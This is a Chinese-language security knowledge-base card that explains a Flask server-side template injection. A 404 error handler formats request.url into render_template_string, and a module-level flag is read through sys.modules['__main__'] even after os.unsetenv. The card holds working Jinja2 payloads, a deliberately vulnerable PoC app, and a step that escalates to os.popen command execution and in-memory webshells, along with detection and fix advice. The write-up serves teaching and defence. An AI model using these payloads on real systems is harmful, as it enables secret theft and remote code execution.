---
id: web-python-ssti-flask-404-request-url-main-module-flag
title: Flask 404 错误页把 request.url 渲染进 render_template_string：SSTI 经 sys.modules['__main__'] 读取 os.unsetenv 后仍驻留的模块级 flag
type: scenario
domain: web
path: web/python/ssti
technique: flask-404-request-url-ssti-main-module-flag-read
tags:
- web
- python
- flask
- ssti
- jinja2
- error-handler
- sys-modules
- flag-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:26:30+08:00'
  notes: 已通读原文并逐张核对22图；404 errorhandler用format拼request.url进render_template_string，图04本地验证sys.modules主模块取flag，与卡一致
url: /docs/web/python/ssti/web-python-ssti-flask-404-request-url-main-module-flag/
draft: false
kb_aliases:
- 404 错误页 SSTI
- request.url 模板注入
- sys.modules __main__ 读 flag
- unsetenv 不清变量
- Flask errorhandler render_template_string
---

## 一句话结论

当 Flask 的 404 错误处理器把请求 URL 用 `"...".format(request.url)` 拼进 `render_template_string` 时，访问不存在路径并把 Jinja 表达式放进 URL 即可触发 SSTI；若应用把 flag 存成模块级变量（`flag=os.getenv("flag")` 后 `os.unsetenv("flag")`），可通过 `__init__.__globals__['__builtins__']` 取 `__import__('sys').modules['__main__'].flag` 读回——`os.unsetenv` 只删环境变量，不删 Python 变量。

## 原理

- `render_template_string` 会把传入字符串当作 Jinja2 模板编译执行；服务端把用户可控的 `request.url` 先 `format` 进模板文本，等于让攻击者控制模板源码，`{{...}}` 会被求值。
- 错误处理器对所有不存在路径生效，攻击面比显式渲染接口更隐蔽：URL 的 path/query 中带 `{{7*7}}` 的请求（需 URL 编码，Flask 复原后进入模板）即可验证。
- 模板上下文默认带有 Flask 注入的 `request`、`config`、`g`、`url_for` 等对象以及 Jinja 全局（`lipsum`、`cycler`、`namespace` 等）。从任意带 Python 函数 globals 的对象（如 `lipsum` 或 `request`）取 `__init__.__globals__['__builtins__']`，即可恢复完整 builtins，再用 `__import__('sys').modules['__main__']` 拿到主模块对象。
- 应用启动脚本里的 `flag=os.getenv("flag")` 是模块全局赋值：`os.unsetenv("flag")` 只是从进程环境表删除条目，`__main__.flag` 仍持有原字符串。因此“unset 环境变量”并不能把 secret 从进程内存移除。
- 本质：模板注入给的是任意表达式求值；secret 的实际驻留位置（模块全局）比它来自哪里（环境变量）更关键，`sys.modules` 提供了按模块名直达全局变量的能力。

## 触发条件

- Flask 错误处理器或其它路由把用户可控输入（`request.url`、`request.path`、query、header 等）拼接到 `render_template_string`/`from_string` 的模板源码。
- 应用主模块（`__main__`）或其它已导入模块中存在敏感全局变量（flag、密钥、token）。
- 模板中至少有一个可触发 `__globals__` 的对象（默认上下文通常满足），builtins 未被禁用。
- 输入未被 WAF 拦截 `{{`、`}}`、`__` 等。

## 利用步骤

1. 访问不存在路径并注入 `{{7*7}}`（URL 编码为 `%7B%7B7*7%7D%7D`）确认模板执行返回 `49`。
2. 确认可恢复 builtins：`{{lipsum.__globals__['__builtins__']}}` 或 `{{request.__init__.__globals__['__builtins__']}}`。
3. 读取主模块变量：`{{x.__init__.__globals__['__builtins__']['__import__']('sys').modules['__main__'].flag}}`（x 为任一模板对象）。
4. 若 `__main__` 不是目标模块（gunicorn/wsgi 场景），改用 `sys.modules` 遍历/按已知模块名取对应全局，或从 `config`/其它对象回溯。
5. 需要命令执行时继续 `__import__('os').popen('id').read()`，或写入源码/路由做内存马。

## PoC

```python
from flask import Flask, request, render_template_string
import os

app = Flask(__name__)
flag = os.getenv("flag")
os.unsetenv("flag")

@app.errorhandler(404)
def page_not_found(e):
    return render_template_string("<h1>The Url {} You Requested Can Not Found</h1>".format(request.url))
```

```text
# 请求（URL 编码后的 Jinja 表达式放在路径里）
GET /%7B%7Bx.__init__.__globals__['__builtins__']['__import__']('sys').modules['__main__'].flag%7D%7D

# 响应中即包含 flag 内容
```

## 变体与关联

- 入口变体：`request.url` 换成 `request.path`、`request.full_path`、query 参数、Referer/UA 头，或 `render_template_string("...{}...".format(user_input))` 的任意业务路由。
- secret 位置变体：模块全局、类属性、蓝图对象、单例配置；在 wsgi 多模块下按 `sys.modules` 名称或从 `__init__.__globals__` 继续走对象图定位。
- 关联：[[web-python-ssti-jinja2-flask-globals-rce]]（Flask 默认上下文对象直接 RCE）、[[web-python-ssti-jinja2-current-app-config-recovery]]（经 config 取应用对象）；本条强调错误页反射入口与 `sys.modules['__main__']` 定位模块级 flag。
- 边界：若用 `render_template` 并把 URL 作为变量传入（自动转义、不参与模板编译），SSTI 不成立；若 flag 只在环境变量且已 unset、模块中也无副本，本手法无目标可读。

## 检测与防御

- 检测：审计 `render_template_string`/`Environment.from_string` 调用链是否含用户输入（尤其错误处理器）；对 URL/路径中出现 `{{`、`}}`、`__class__`、`__globals__`、`sys.modules` 的请求告警；监控 404 响应中出现模板求值结果。
- 修复：错误页使用固定模板 `render_template("404.html", url=request.url)`，URL 仅作为变量输出并依赖自动转义；禁止把用户输入拼进模板源码。
- 加固：模板环境移除不必要全局/禁用危险属性访问（sandbox）；secret 不长期驻留 Python 全局（按需读取、用完即弃），并对进程内存/调试接口做收敛。
